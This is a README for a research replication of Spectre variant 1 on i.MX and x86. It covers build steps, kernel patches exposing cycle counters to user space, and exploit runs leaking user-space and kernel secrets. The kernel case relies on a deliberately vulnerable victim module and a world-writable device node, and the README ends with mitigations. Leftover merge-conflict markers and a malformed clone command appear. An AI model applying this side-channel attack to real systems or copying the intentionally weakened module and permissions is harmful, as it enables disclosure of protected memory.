# Spectre replication on imx

## Setup Build environment
### Fetch the source
+ Clone the repository and install udev rule
```
~$ https://github.com/xroumegue/spectre.git
~$ cd spectre
spectre$ sudo cp victim/99-spectre.rules /etc/udev/rules.d
spectre$ sudo systemctl restart udev
```

### imx6
Checkout a imx6 kernel on imx_4.9.11_1.0.0_ga, and apply the patches in
patches folder.

```
spectre$ git clone https://github.com/nxp-imx/linux-imx.git
spectre$ cd linux-imx
linux-imx$ git checkout imx_4.9.11_1.0.0_ga
linux-imx$ git am ../patches/*\**
linux-imx$ make
linux-imx$ export KDIR=$(pwd)
```


### imx8
TBD

## Building
### Timing measurement method selection
Measuring the time to load an address, and estimate the  with reasonable accuracy can be achieved
in several ways.

#### Use of hardware counter
##### x86
The x86 platform exposes its Time Stamp Counter (aka tsc) through a dedicated instruction,
(rdtsc) and does not require privileged mode.
##### ARM
The most hardware accurate counter is the cycle counter in each Performance Monitoring Unit (aka pmu),
but can't be read from user mode with tweaking the pmu configuration register.
Hence, a kernel patch is required to enable the cycle counters and enable their access from user land.

#### Use of a dedicated counting thread
A thread, scheduled on another core, which continuously increments a variable can be used
as monotonic counter. Despite the counter accuracy is pretty low, cache hit and miss can be distinguished.

Using such method does not require any privileged mode, and hence is a good candidate for a real hack.

#### Use of a libc gettimeofday
gettimeofday() is usually accelerated on modern linux system thanks to the Virtual Dynamic Shared object aka [VDSO](http://man7.org/linux/man-pages/man7/vdso.7.html). The kernel exposes some syscall through a shared library, preventing a heavy context switch and its associated measuring noise.

This helps to provide a ns/us accuracy considering the latency introduced by the system call should be negligible (assuming the system call latency is roughly constant).

#### Selecting the method
A compiler switch COUNTER selects the timing measurement method:
* COUNTER=HW for selecting the hardware counter method
* COUNTER=THREAD for selecting the counting thread method
* COUNTER=POSIX for selecting the libc method

For example,
```
spectre$ make COUNTER=THREAD
```

### x86
```
spectre$ make
```

### ARMv7 (imx6)

```
spectre$ CROSS_COMPILE=arm-linux-gnueabihf-
spectre$ make CROSS_COMPILE=$CROSS_COMPILE CC=${CROSS_COMPILE}gcc KDIR=${KDIR} ARCH=arm clean
spectre$ make CROSS_COMPILE=$CROSS_COMPILE CC=${CROSS_COMPILE}gcc KDIR=${KDIR} ARCH=arm all
```

### ARMv8 (imx8)
TBD


## Running the exploit
### Spectre Variant 1
#### Leaking userspace secret
Run the spectre application, without having loaded the spectre_victim kernel
module.

+ Unload the module if previously loaded.
```
spectre$ lsmod | grep spectre_victim && sudo rmmod spectre_victim
```

+ Run the exploit
```
spectre$ ./spectre
Reading 40 bytes:
Reading at malicious_x = 0xffffffffffdff248... Success: 0x54=’T’ score=25 (second best: 0x00 score=10)
Reading at malicious_x = 0xffffffffffdff249... Success: 0x68=’h’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff24a... Success: 0x65=’e’ score=33 (second best: 0x00 score=14)
Reading at malicious_x = 0xffffffffffdff24b... Success: 0x20=’ ’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff24c... Success: 0x4D=’M’ score=475 (second best: 0x00 score=235)
Reading at malicious_x = 0xffffffffffdff24d... Success: 0x61=’a’ score=21 (second best: 0x01 score=8)
Reading at malicious_x = 0xffffffffffdff24e... Success: 0x67=’g’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff24f... Success: 0x69=’i’ score=555 (second best: 0x6A score=275)
Reading at malicious_x = 0xffffffffffdff250... Success: 0x63=’c’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff251... Success: 0x20=’ ’ score=165 (second best: 0x00 score=80)
Reading at malicious_x = 0xffffffffffdff252... Success: 0x57=’W’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff253... Success: 0x6F=’o’ score=65 (second best: 0x01 score=30)
Reading at malicious_x = 0xffffffffffdff254... Success: 0x72=’r’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff255... Success: 0x64=’d’ score=59 (second best: 0x00 score=27)
Reading at malicious_x = 0xffffffffffdff256... Success: 0x73=’s’ score=51 (second best: 0x00 score=23)
Reading at malicious_x = 0xffffffffffdff257... Success: 0x20=’ ’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff258... Success: 0x61=’a’ score=77 (second best: 0x00 score=36)
Reading at malicious_x = 0xffffffffffdff259... Success: 0x72=’r’ score=19 (second best: 0x01 score=7)
Reading at malicious_x = 0xffffffffffdff25a... Success: 0x65=’e’ score=93 (second best: 0x01 score=44)
Reading at malicious_x = 0xffffffffffdff25b... Success: 0x20=’ ’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff25c... Unclear: 0x53=’S’ score=999 (second best: 0x54 score=696)
Reading at malicious_x = 0xffffffffffdff25d... Success: 0x71=’q’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff25e... Success: 0x75=’u’ score=53 (second best: 0x01 score=24)
Reading at malicious_x = 0xffffffffffdff25f... Success: 0x65=’e’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff260... Success: 0x61=’a’ score=51 (second best: 0x00 score=23)
Reading at malicious_x = 0xffffffffffdff261... Success: 0x6D=’m’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff262... Unclear: 0x69=’i’ score=999 (second best: 0x00 score=580)
Reading at malicious_x = 0xffffffffffdff263... Success: 0x73=’s’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff264... Success: 0x68=’h’ score=265 (second best: 0x00 score=130)
Reading at malicious_x = 0xffffffffffdff265... Success: 0x20=’ ’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff266... Success: 0x4F=’O’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff267... Success: 0x73=’s’ score=181 (second best: 0x00 score=88)
Reading at malicious_x = 0xffffffffffdff268... Success: 0x73=’s’ score=105 (second best: 0x01 score=50)
Reading at malicious_x = 0xffffffffffdff269... Success: 0x69=’i’ score=151 (second best: 0x6A score=73)
Reading at malicious_x = 0xffffffffffdff26a... Success: 0x66=’f’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff26b... Success: 0x72=’r’ score=23 (second best: 0x00 score=9)
Reading at malicious_x = 0xffffffffffdff26c... Success: 0x61=’a’ score=71 (second best: 0x00 score=33)
Reading at malicious_x = 0xffffffffffdff26d... Success: 0x67=’g’ score=187 (second best: 0x00 score=91)
Reading at malicious_x = 0xffffffffffdff26e... Success: 0x65=’e’ score=2
Reading at malicious_x = 0xffffffffffdff26f... Success: 0x2E=’.’ score=23 (second best: 0x01 score=9)
```

### Leaking a kernel secret through a kernel victim (gadget)
+ Load the "collaborative" module
```
spectre$ sudo insmod victim/spectre_victim.ko
```

+ Check the permission on device node
```
spectre$ ls -l /dev/spectre
crw-rw-rw- 1 root root 10, 52 Feb  8 15:17 /dev/spectre
```

+ If device node is not other writeable, you can change the permission:
```
spectre$ chmod 666 /dev/spectre
```

+ Run the exploit
```
spectre$ ./spectre
Reading 44 bytes:
Reading at malicious_x = 0x6e9db8b6ce58... Success: 0x54=’T’ score=2
Reading at malicious_x = 0x6e9db8b6ce59... Unclear: 0x68=’h’ score=999 (second best: 0x69 score=935)
Reading at malicious_x = 0x6e9db8b6ce5a... Success: 0x65=’e’ score=7 (second best: 0x0C score=1)
Reading at malicious_x = 0x6e9db8b6ce5b... Unclear: 0x20=’ ’ score=999 (second best: 0x24 score=783)
Reading at malicious_x = 0x6e9db8b6ce5c... Success: 0x71=’q’ score=7 (second best: 0x0A score=1)
Reading at malicious_x = 0x6e9db8b6ce5d... Success: 0x75=’u’ score=2
Reading at malicious_x = 0x6e9db8b6ce5e... Success: 0x69=’i’ score=2
Reading at malicious_x = 0x6e9db8b6ce5f... Success: 0x63=’c’ score=2
Reading at malicious_x = 0x6e9db8b6ce60... Success: 0x6B=’k’ score=13 (second best: 0x6C score=4)
Reading at malicious_x = 0x6e9db8b6ce61... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce62... Success: 0x62=’b’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce63... Success: 0x72=’r’ score=2
Reading at malicious_x = 0x6e9db8b6ce64... Success: 0x6F=’o’ score=2
Reading at malicious_x = 0x6e9db8b6ce65... Success: 0x77=’w’ score=2
Reading at malicious_x = 0x6e9db8b6ce66... Success: 0x6E=’n’ score=7 (second best: 0x0A score=1)
Reading at malicious_x = 0x6e9db8b6ce67... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce68... Success: 0x66=’f’ score=2
Reading at malicious_x = 0x6e9db8b6ce69... Success: 0x6F=’o’ score=2
Reading at malicious_x = 0x6e9db8b6ce6a... Success: 0x78=’x’ score=7 (second best: 0x79 score=1)
Reading at malicious_x = 0x6e9db8b6ce6b... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce6c... Success: 0x6A=’j’ score=2
Reading at malicious_x = 0x6e9db8b6ce6d... Success: 0x75=’u’ score=2
Reading at malicious_x = 0x6e9db8b6ce6e... Success: 0x6D=’m’ score=2
Reading at malicious_x = 0x6e9db8b6ce6f... Success: 0x70=’p’ score=7 (second best: 0x71 score=1)
Reading at malicious_x = 0x6e9db8b6ce70... Success: 0x73=’s’ score=2
Reading at malicious_x = 0x6e9db8b6ce71... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce72... Success: 0x6F=’o’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce73... Success: 0x76=’v’ score=2
Reading at malicious_x = 0x6e9db8b6ce74... Success: 0x65=’e’ score=2
Reading at malicious_x = 0x6e9db8b6ce75... Success: 0x72=’r’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce76... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce77... Success: 0x74=’t’ score=2
Reading at malicious_x = 0x6e9db8b6ce78... Success: 0x68=’h’ score=131 (second best: 0x69 score=63)
Reading at malicious_x = 0x6e9db8b6ce79... Success: 0x65=’e’ score=2
Reading at malicious_x = 0x6e9db8b6ce7a... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce7b... Success: 0x6C=’l’ score=2
Reading at malicious_x = 0x6e9db8b6ce7c... Success: 0x61=’a’ score=7 (second best: 0x0B score=1)
Reading at malicious_x = 0x6e9db8b6ce7d... Success: 0x7A=’z’ score=2
Reading at malicious_x = 0x6e9db8b6ce7e... Success: 0x79=’y’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce7f... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce80... Success: 0x64=’d’ score=2
Reading at malicious_x = 0x6e9db8b6ce81... Success: 0x6F=’o’ score=2
Reading at malicious_x = 0x6e9db8b6ce82... Success: 0x67=’g’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce83... Success: 0x2E=’.’ score=2
```

Note the kernel secret .i.e. "The quick brown fox jumps over the lazy dog." is
different than the userspace secret .i.e. "The Magic Words are squeamish
Ossifrage."

The kernel attacks follows this scheme:

+ Determine the secret address, and figure out the malicious offset (secret
- array1)
The gadget module exposes the malicious offset (and secret !) through sysfs
```
spectre$ cat /sys/kernel/spectre/secret
6e9db8b6ce58 The quick brown fox jumps over the lazy dog.
```

+ Figure out how to control the exploit parameter, and how to measure the side
channel.
The gagdet device map is mmapable so the attacker can control the malicious
offset, and exploit the side channel through array2 from userspace.


+ Exercise the victim so that the secret is leaked through the side channel.
The attack is performing the secret leak doing read of a sysfs file (no matter
the output of the read)
```
spectre$ cat /sys/kernel/spectre/gadget
6e9db8b6ce83
```

## Mitigations ##

### Spectre Variant 1 ###
#### Linux kernel ####
[ARM Patches](https://lkml.org/lkml/2018/1/3/754) are currently under review and discussions which adds a 'builtin
barrier', called nospec_array_ptr() to ensure no speculation are taking place
in construct implementing out-of-bounds checking.



#### Compiler ####
A builtin function '__load___no_speculate' should be added to [GCC](https://gcc.gnu.org/ml/gcc-patches/2018-01/msg00205.html) and [LLVM](https://reviews.llvm.org/D41760),
aiming to implement safely a out-bounds check.

#### Userspace header ####
ARM provides an [header file](https://github.com/arm-software/speculation-barrier) containing wrapper around the 'load no speculate'
builtin function.

#### Enabling the mitigations ####
Add MITIGATION=1 to make arguments, such as
```
make MITIGATION=1
```

Please note those mitigations are supported so far only on ARM architecture.

<<<<<<< HEAD
Compile spectre for x86:
make
=======
>>>>>>> 011552b (README: Elaborate the build and reproduction steps.)
